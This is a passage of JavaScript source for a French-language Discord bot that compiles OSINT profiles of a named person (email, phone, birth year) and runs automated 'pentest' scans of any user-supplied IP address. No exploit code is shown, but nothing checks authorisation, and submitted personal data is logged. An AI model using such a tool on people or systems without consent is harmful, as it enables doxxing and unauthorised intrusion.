  allResults["🧠 Analyse Croisée"] = osintEngines.smartCorrelation(allResults);

  // 6. STATISTIQUES
  const totalFindings = Object.values(allResults).flat().length;
  const highFindings = Object.values(allResults).flat().filter(f => f.severity === 'High' || f.severity === 'Critical').length;
  const mediumFindings = Object.values(allResults).flat().filter(f => f.severity === 'Medium').length;
  const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);
  allResults["📊 Statistiques"] = [
    { type: "Temps", name: "Durée totale", severity: "Info", detail: `${elapsed}s` },
    { type: "Volume", name: "Résultats", severity: "Info", detail: `${totalFindings} findings` },
    { type: "Alerts", name: "Alertes haute sévérité", severity: "High", detail: `${highFindings} alertes High/Critical` },
    { type: "Medium", name: "Alertes moyennes", severity: "Medium", detail: `${mediumFindings} alertes Medium` }
  ];
  return allResults;
}

// ===================== GÉNÉRATEUR DE RAPPORT OSINT =====================
function generateOSINTReport(results, target) {
  let score = 100;
  const breachCount = Object.values(results).flat().filter(f => f.type === "Breach" || f.severity === "Critical").length;
  const platformFound = Object.values(results).flat().filter(f => f.type === "Réseau social" && f.severity === "High").length;
  const emailsFound = Object.values(results).flat().filter(f => f.detail && f.detail.includes('@') && (f.name === 'Compte trouvé' || f.type === 'GitHub Commits')).length;

  if (breachCount > 0) score -= 20;
  if (platformFound > 5) score -= 10;
  if (emailsFound > 1) score -= 5;

  const riskLevel = score >= 80 ? '✅ Faible' : score >= 60 ? '⚠️ Modéré' : score >= 40 ? '🔴 Élevé' : '🚨 Critique';
  const riskColor = score >= 80 ? 0x2ecc71 : score >= 60 ? 0xf39c12 : score >= 40 ? 0xe74c3c : 0xff0000;

  const sections = [];
  for (const [category, findings] of Object.entries(results)) {
    if (findings.length === 0) continue;
    let sectionContent = `**${category}**\n\n`;
    const bySeverity = { Critical: [], High: [], Medium: [], Low: [], Info: [] };
    for (const f of findings) {
      const sev = f.severity || 'Info';
      if (bySeverity[sev]) bySeverity[sev].push(f);
    }
    for (const [sev, items] of Object.entries(bySeverity)) {
      if (items.length === 0) continue;
      const prefix = sev === 'Critical' ? '🚨' : sev === 'High' ? '🔴' : sev === 'Medium' ? '🟡' : sev === 'Low' ? '🟢' : 'ℹ️';
      for (const item of items) {
        sectionContent += `${prefix} **${item.name}**`;
        if (item.detail) sectionContent += `\n   └ ${item.detail}`;
        sectionContent += '\n';
      }
    }
    sections.push(sectionContent);
  }

  const scoreMessage = `**🔢 Score de Risque Numérique: ${score}/100** — ${riskLevel}\n\n` +
    `**Analyse:**\n` +
    `• Fuites de données: ${breachCount > 0 ? `⚠️ ${breachCount} fuite(s)` : '✅ Aucune fuite'}\n` +
    `• Réseaux sociaux exposés: ${platformFound > 0 ? `⚠️ ${platformFound} compte(s)` : '✅ Aucun'}\n` +
    `• Emails additionnels: ${emailsFound > 0 ? `⚠️ ${emailsFound} email(s)` : '✅ Aucun'}\n\n` +
    `_Le score reflète l'exposition numérique globale._`;

  const recommendations = generateOSINTRecommendations(results, score);
  return { sections, scoreMessage, riskLevel, score, riskColor, recommendations };
}

function generateOSINTRecommendations(results, score) {
  const reco = [];
  const hasBreach = Object.values(results).flat().some(f => f.severity === 'Critical' && f.type === 'Breach');
  const hasManyPlatforms = Object.values(results).flat().filter(f => f.type === "Réseau social").length > 3;
  const hasEmailExposed = Object.values(results).flat().some(f => f.detail && f.detail.includes('email') && f.type === 'GitHub Profile');
  const hasAvatar = Object.values(results).flat().some(f => f.type === 'Avatar OSINT');

  if (hasBreach) reco.push('🔴 **URGENT — Fuite de données**: Changez immédiatement votre mot de passe sur TOUS les sites concernés. Activez l\'authentification à deux facteurs (2FA/MFA).');
  if (hasEmailExposed) reco.push('🔴 **Email exposé**: Votre email est visible sur GitHub. Allez dans Settings > Emails et cochez "Keep my email addresses private".');
  if (hasAvatar) reco.push('🟡 **Avatar Gravatar**: Votre Gravatar est lié à cet email. Supprimez ou rendez privé votre profil sur https://gravatar.com.');
  if (hasManyPlatforms) reco.push('🟡 **Empreinte numérique large**: Vous êtes présent sur plusieurs plateformes. Vérifiez les paramètres de confidentialité.');
  if (score < 60) reco.push('🟡 **Score de risque élevé**: Envisagez une "purge numérique" — supprimez les comptes inutilisés.');
  if (score >= 80) reco.push('✅ **Bonne hygiène numérique**: Votre empreinte est bien contrôlée.');
  reco.push('📋 **Recommandation générale**: Utilisez https://haveibeenpwned.com pour surveiller vos emails.');
  return reco;
}

// ===================== GÉNÉRATION DU RAPPORT
function generateReport(url, results) {
  let report = "";
  const line = "═".repeat(78);

  report += `${line}\n`;
  report += `  🛡️ OCTOGONE SECURITY — RAPPORT D'AUDIT DE SÉCURITÉ COMPLET\n`;
  report += `${line}\n\n`;
  report += `  CIBLE: ${url}\n`;
  report += `  DATE: ${new Date().toISOString().replace('T', ' ').substring(0, 19)}\n`;
  report += `  TYPE: Audit automatique de sécurité (pentest complet)\n\n`;
  report += `${line}\n\n`;

  // Statistiques
  let totalFindings = 0;
  let criticals = 0, highs = 0, mediums = 0, lows = 0, infos = 0;

  for (const [module, findings] of Object.entries(results)) {
    for (const finding of findings) {
      totalFindings++;
      const sev = finding.severity.toLowerCase();
      if (sev === 'critical') criticals++;
      else if (sev === 'high') highs++;
      else if (sev === 'medium') mediums++;
      else if (sev === 'low') lows++;
      else if (sev === 'info') infos++;
    }
  }

  report += `  📊 RÉSUMÉ DES RÉSULTATS\n`;
  report += `  ${"─".repeat(40)}\n`;
  report += `  Total des findings: ${totalFindings}\n`;
  report += `  🔴 Critique: ${criticals}\n`;
  report += `  🟠 Élevé: ${highs}\n`;
  report += `  🟡 Moyen: ${mediums}\n`;
  report += `  🔵 Faible: ${lows}\n`;
  report += `  ⚪ Information: ${infos}\n\n`;
  report += `${line}\n\n`;

  // Détail par module
  for (const [module, findings] of Object.entries(results)) {
    report += `  📌 MODULE: ${module}\n`;
    report += `  ${"─".repeat(40)}\n\n`;

    for (const finding of findings) {
      let sevIcon = "⚪";
      if (finding.severity.toLowerCase() === 'critical') sevIcon = "🔴";
      else if (finding.severity.toLowerCase() === 'high') sevIcon = "🟠";
      else if (finding.severity.toLowerCase() === 'medium') sevIcon = "🟡";
      else if (finding.severity.toLowerCase() === 'low') sevIcon = "🔵";

      report += `  ${sevIcon} [${finding.severity.toUpperCase()}] ${finding.name}\n`;
      report += `     Type: ${finding.type}\n`;
      report += `     Détail: ${finding.detail}\n\n`;
    }
    report += `  ${"·".repeat(40)}\n\n`;
  }

  // Recommandations générales
  report += `${line}\n`;
  report += `  🛡️ RECOMMANDATIONS GÉNÉRALES\n`;
  report += `  ${"─".repeat(40)}\n\n`;

  const recommendations = [
    criticals > 0 ? "Corriger immédiatement toutes les vulnérabilités critiques." : null,
    highs > 0 ? "Planifier la correction des vulnérabilités élevées dans les plus brefs délais." : null,
    "Implémenter un WAF (Web Application Firewall) pour une protection supplémentaire.",
    "Activer HSTS (HTTP Strict Transport Security) sur l'ensemble du site.",
    "Ajouter les headers de sécurité: X-Frame-Options, X-Content-Type-Options, CSP.",
    "Utiliser HTTPS uniquement et forcer la redirection HTTP → HTTPS.",
    "Effectuer des tests d'intrusion réguliers et automatiser la surveillance.",
    "Mettre à jour tous les logiciels, frameworks et dépendances régulièrement.",
    "Implémenter une politique de mots de passe forts et l'authentification multi-facteurs.",
    "Configurer un rate limiting pour prévenir les attaques par force brute.",
    "Auditer les permissions CORS et les configurations de partage de ressources.",
    "Désactiver le directory listing sur le serveur web.",
    "Valider et assainir toutes les entrées utilisateur (prévention XSS, SQLi).",
    "Utiliser des tokens CSRF dans tous les formulaires.",
    "Mettre en place une politique de sécurité des cookies (Secure, HttpOnly, SameSite)."
  ].filter(r => r !== null);

  for (let i = 0; i < recommendations.length; i++) {
    report += `  ${i + 1}. ${recommendations[i]}\n`;
  }
  report += `\n${line}\n`;
  report += `  🔒 RAPPORT GÉNÉRÉ PAR OCTOGONE SECURITY BOT\n`;
  report += `  ⚠️ Usage strictement éducatif et légal — Utilisation autorisée uniquement\n`;
  report += `  📅 ${new Date().toISOString()}\n`;
  report += `${line}\n`;

  return report;
}

// ===================== READY
client.once(Events.ClientReady, () => {
  console.log(`🟢 Bot online: ${client.user.tag}`);
});

// ===================== HOME
function homeEmbed() {
  return new EmbedBuilder()
    .setColor(0x111111)
    .setTitle("🛡️ OCTOGONE SECURITY DASHBOARD")
    .setDescription(
      "### Modules disponibles\n\n" +
      "🔎 OSINT → analyse d'informations publiques \n" +
      "🛡️ PENTEST → test de sécurité automatisé (scan complet)\n\n" +
      "⚖️ Usage strictement éducatif et légal\n\n" +
      "**Cliquez sur un module ci-dessous pour commencer.**"
    )
    .setThumbnail('attachment://logo.png');
}

// ===================== BUTTONS
function menu() {
  return new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId('osint')
      .setLabel('🔎 OSINT')
      .setStyle(ButtonStyle.Success),

    new ButtonBuilder()
      .setCustomId('pentest')
      .setLabel('🛡️ PENTEST')
      .setStyle(ButtonStyle.Danger)
  );
}

// ===================== INTERACTION HANDLER (COMMANDES + BOUTONS + MODALS)
client.on(Events.InteractionCreate, async (i) => {
  // ----- COMMANDE /setup
  if (i.isChatInputCommand() && i.commandName === 'setup') {
    await i.reply({
      embeds: [homeEmbed()],
      components: [menu()],
      files: [logo]
    });
    return;
  }

  // ----- BOUTONS
  if (i.isButton()) {
    // ================= OSINT
    if (i.customId === 'osint') {
      const modal = new ModalBuilder()
        .setCustomId('osint_modal')
        .setTitle('🔎 Formulaire OSINT');

      const nomInput = new TextInputBuilder().setCustomId('nom').setLabel("Nom").setStyle(TextInputStyle.Short).setRequired(false);
      const prenomInput = new TextInputBuilder().setCustomId('prenom').setLabel("Prénom").setStyle(TextInputStyle.Short).setRequired(false);
      const emailInput = new TextInputBuilder().setCustomId('email').setLabel("Email").setStyle(TextInputStyle.Short).setRequired(false);
      const telInput = new TextInputBuilder().setCustomId('telephone').setLabel("Téléphone").setStyle(TextInputStyle.Short).setRequired(false);
      const anneeInput = new TextInputBuilder().setCustomId('annee').setLabel("Année de naissance").setStyle(TextInputStyle.Short).setRequired(false);

      modal.addComponents(
        new ActionRowBuilder().addComponents(nomInput),
        new ActionRowBuilder().addComponents(prenomInput),
        new ActionRowBuilder().addComponents(emailInput),
        new ActionRowBuilder().addComponents(telInput),
        new ActionRowBuilder().addComponents(anneeInput)
      );

      await i.showModal(modal);
    }

    // ================= PENTEST
    if (i.customId === 'pentest') {
      const modal = new ModalBuilder()
        .setCustomId('pentest_modal')
        .setTitle('🛡️ Formulaire PENTEST');

      const urlInput = new TextInputBuilder()
        .setCustomId('url')
        .setLabel("URL complète (http://IP:PORT)")
        .setStyle(TextInputStyle.Short)
        .setPlaceholder("http://192.168.1.1:8080")
        .setRequired(true);

      modal.addComponents(
        new ActionRowBuilder().addComponents(urlInput)
      );

      await i.showModal(modal);
    }
  }

  // ----- MODAL SUBMITS
  if (i.isModalSubmit()) {
    const log = await client.channels.fetch(LOG_CHANNEL);

    if (i.customId === 'osint_modal') {
      await i.deferReply({ flags: MessageFlags.Ephemeral });

      const nom = i.fields.getTextInputValue('nom') || "Non renseigné";
      const prenom = i.fields.getTextInputValue('prenom') || "Non renseigné";
      const email = i.fields.getTextInputValue('email') || "Non renseigné";
      const telephone = i.fields.getTextInputValue('telephone') || "Non renseigné";
      const annee = i.fields.getTextInputValue('annee') || "Non renseigné";
      const nomComplet = `${prenom} ${nom}`.trim();

      // Log dans le channel
      const logEmbed = new EmbedBuilder()
        .setColor(0x00ff88)
        .setTitle("🔎 LOG : Nouvelle requête OSINT")
        .setDescription(`Utilisateur : **${i.user.tag}** (<@${i.user.id}>)`)
        .addFields(
          { name: "Nom", value: nom, inline: true },
          { name: "Prénom", value: prenom, inline: true },
          { name: "Email", value: email, inline: true },
          { name: "Téléphone", value: telephone, inline: true },
          { name: "Année", value: annee, inline: true }
        )
        .setTimestamp();
      await log.send({ embeds: [logEmbed] });

      try {
        // Lancer l'analyse OSINT complète
        const target = { nom, prenom, email, telephone, annee };
        const results = await runOSINT(target);
        const report = generateOSINTReport(results, target);

        // Embed principal
        const embed = new EmbedBuilder()
          .setColor(report.riskColor)
          .setTitle(`🔍 Rapport OSINT — ${nomComplet}`)
          .setDescription(`**Score de risque numérique: ${report.score}/100 — ${report.riskLevel}**\n\n${report.scoreMessage}`)
          .setFooter({ text: 'Octogone Security OSINT Engine — Données publiques uniquement' })
          .setTimestamp();

        // Ajouter les sections (max 5)
        let fieldIndex = 0;
        for (const section of report.sections.slice(0, 5)) {
          const titleMatch = section.match(/\*\*(.+?)\*\*/);
          const title = titleMatch ? titleMatch[1] : 'Section';
          const content = section.replace(/\*\*.+?\*\*\n\n/, '').substring(0, 1020);
          embed.addFields({ name: title, value: content || 'Aucun résultat', inline: false });
          fieldIndex++;
        }

        // Recommandations
        const recoText = report.recommendations.map(r => r.substring(0, 250)).join('\n\n').substring(0, 1024);
        embed.addFields({ name: '� Recommandations', value: recoText, inline: false });

        await i.editReply({ embeds: [embed], flags: MessageFlags.Ephemeral });

        // Générer et envoyer le rapport complet en fichier TXT
        let fullReport = `╔═══════════════════════════════════════════════════════════════╗\n`;
        fullReport += `║          OCTOGONE SECURITY — RAPPORT OSINT COMPLET            ║\n`;
        fullReport += `╠═══════════════════════════════════════════════════════════════╣\n`;
        fullReport += `║  Cible: ${nomComplet.padEnd(45)}║\n`;
        fullReport += `║  Email: ${String(email).padEnd(46)}║\n`;
        fullReport += `║  Téléphone: ${String(telephone).padEnd(42)}║\n`;
        fullReport += `║  Date: ${new Date().toLocaleDateString('fr-FR').padEnd(46)}║\n`;
        fullReport += `╚═══════════════════════════════════════════════════════════════╝\n\n`;
        fullReport += `� SCORE DE RISQUE NUMÉRIQUE: ${report.score}/100 — ${report.riskLevel}\n`;
        fullReport += `${'═'.repeat(70)}\n`;

        for (const section of report.sections) {
          const cleanSection = section.replace(/\*\*/g, '').replace(/└/g, '').replace(/\n   /g, '\n  ');
          fullReport += `\n${cleanSection}\n${'─'.repeat(70)}\n`;
        }

        fullReport += `\n📋 RECOMMANDATIONS\n${'═'.repeat(70)}\n\n`;
        report.recommendations.forEach((r, idx) => { fullReport += `${idx + 1}. ${r}\n\n`; });
        fullReport += `\n${'═'.repeat(70)}\n`;
        fullReport += `Généré par Octogone Security OSINT Engine\n`;
        fullReport += `Sources: Sources publiques uniquement — données open-source et OSINT\n`;
        fullReport += `${'═'.repeat(70)}\n`;

        const buffer = Buffer.from(fullReport, 'utf8');
        const file = new AttachmentBuilder(buffer, { name: `OSINT_${nomComplet.replace(/\s+/g, '_')}_${Date.now()}.txt` });

        await i.followUp({
          content: '📄 **Rapport OSINT complet**',
          files: [file],
          flags: MessageFlags.Ephemeral
        });

      } catch (error) {
        console.error('Erreur OSINT:', error);
        await i.editReply({
          content: `❌ **Erreur lors de l'analyse OSINT**\n\`\`\`${error.message}\`\`\`\nRéessayez dans quelques instants.`,
          flags: MessageFlags.Ephemeral
        });
      }
    }

    // ================= PENTEST
    if (i.customId === 'pentest_modal') {
      const rawUrl = i.fields.getTextInputValue('url').trim();

      // Validation : on refuse les noms de domaine
      if (!rawUrl.startsWith('http://') && !rawUrl.startsWith('https://')) {
        return i.reply({
          content: "❌ **Erreur :** L'URL doit commencer par `http://` ou `https://`\nExemple: `http://192.168.1.1:8080`",
          flags: MessageFlags.Ephemeral
        });
      }

      // Extraire l'hôte
      let hostname;
      try {
        const parsed = new URL(rawUrl);
        hostname = parsed.hostname;
      } catch {
        return i.reply({
          content: "❌ **Erreur :** URL invalide. Format attendu: `http://192.168.1.1:8080`",
          flags: MessageFlags.Ephemeral
        });
      }

      // Vérifier que c'est bien une IP et pas un nom de domaine
      const isIp = /^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(hostname);
      if (!isIp) {
        return i.reply({
          content: "❌ **Accès refusé :** Les noms de domaine sont interdits sans autorisation explicite.\n\nVeuillez fournir une **adresse IP** uniquement.\nFormat: `http://IP:PORT` ou `https://IP:PORT`",
          flags: MessageFlags.Ephemeral
        });
      }

      await i.reply({ content: "⏳ Scan initial en cours...", flags: MessageFlags.Ephemeral });

      // Envoyer le log
      const embed = new EmbedBuilder()
        .setColor(0xff0033)
        .setTitle("🛡️ LOG : Nouvelle requête PENTEST")
        .setDescription(`Utilisateur : **${i.user.tag}** (<@${i.user.id}>)`)
        .addFields(
          { name: "URL ciblée", value: rawUrl, inline: true },
          { name: "Date", value: new Date().toISOString().split('T')[0], inline: true }
        )
        .setTimestamp();

      await log.send({ embeds: [embed] });

      // LANCER LE SCAN COMPLET
      try {
        const allResults = await runFullScan(rawUrl, i);

        // Générer le rapport
        const reportContent = generateReport(rawUrl, allResults);

        // Créer le fichier rapport
        const reportBuffer = Buffer.from(reportContent, 'utf-8');
        const reportAttachment = new AttachmentBuilder(reportBuffer, { name: `RAPPORT_PENTEST_${Date.now()}.txt` });

        // Statistiques pour l'embed
        let criticals = 0, highs = 0, mediums = 0, lows = 0, infos = 0;
        let totalFindings = 0;

        for (const findings of Object.values(allResults)) {
          for (const f of findings) {
            totalFindings++;
            const sev = f.severity.toLowerCase();
            if (sev === 'critical') criticals++;
            else if (sev === 'high') highs++;
            else if (sev === 'medium') mediums++;
            else if (sev === 'low') lows++;
            else if (sev === 'info') infos++;
          }
        }

        // Trouver les vulnérabilités critiques/high pour les lister
        const criticalFindings = [];
        const highFindings = [];
        for (const [module, findings] of Object.entries(allResults)) {
          for (const f of findings) {
            if (f.severity.toLowerCase() === 'critical') criticalFindings.push(`🔴 [${module}] ${f.name}: ${f.detail.substring(0, 100)}`);
            else if (f.severity.toLowerCase() === 'high') highFindings.push(`🟠 [${module}] ${f.name}: ${f.detail.substring(0, 100)}`);
          }
        }

        const resultEmbed = new EmbedBuilder()
          .setColor(criticals > 0 ? 0xff0000 : highs > 0 ? 0xff6600 : 0x00ff00)
          .setTitle(`✅ Scan terminé — ${totalFindings} findings`)
          .setDescription(
            `**Cible :** ${rawUrl}\n\n` +
            `**📊 Résumé :**\n` +
            `🔴 Critique: **${criticals}**\n` +
            `🟠 Élevé: **${highs}**\n` +
            `🟡 Moyen: **${mediums}**\n` +
            `🔵 Faible: **${lows}**\n` +
            `⚪ Information: **${infos}**\n\n` +
            (criticals > 0 || highs > 0 ? "**⚠️ Vulnérabilités critiques détectées :**\n" +
              [...criticalFindings, ...highFindings].slice(0, 5).join('\n') + "\n\n" : "") +
            `📄 **Rapport complet** en fichier texte ci-joint.`
          )
          .setFooter({ text: "Octogone Security — Pentest Automatique" })
          .setTimestamp();

        await i.editReply({
          embeds: [resultEmbed],
          files: [reportAttachment, logo],
          flags: MessageFlags.Ephemeral
        });

        // Log détaillé dans le channel de log
        const logEmbed = new EmbedBuilder()
          .setColor(0xff0033)
          .setTitle("📋 RÉSULTATS DU SCAN PENTEST")
          .setDescription(
            `**Cible :** ${rawUrl}\n` +
            `**Utilisateur :** ${i.user.tag}\n\n` +
            `**Résumé :** ${totalFindings} findings\n` +
            `🔴 ${criticals} critiques | 🟠 ${highs} élevés | 🟡 ${mediums} moyens | 🔵 ${lows} faibles | ⚪ ${infos} infos`
          )
          .addFields(
            { name: "Top vulnérabilités", value: criticalFindings.length > 0 ? criticalFindings.slice(0, 3).join('\n') : "Aucune critique détectée", inline: false }
          )
          .setTimestamp();

        await log.send({ embeds: [logEmbed] });

      } catch (scanError) {
        console.error("Erreur scan:", scanError);
        await i.editReply({
          content: `❌ **Erreur lors du scan :** ${scanError.message}. Veuillez réessayer.`,
          flags: MessageFlags.Ephemeral
        });
      }
    }
  }
});

client.login(TOKEN);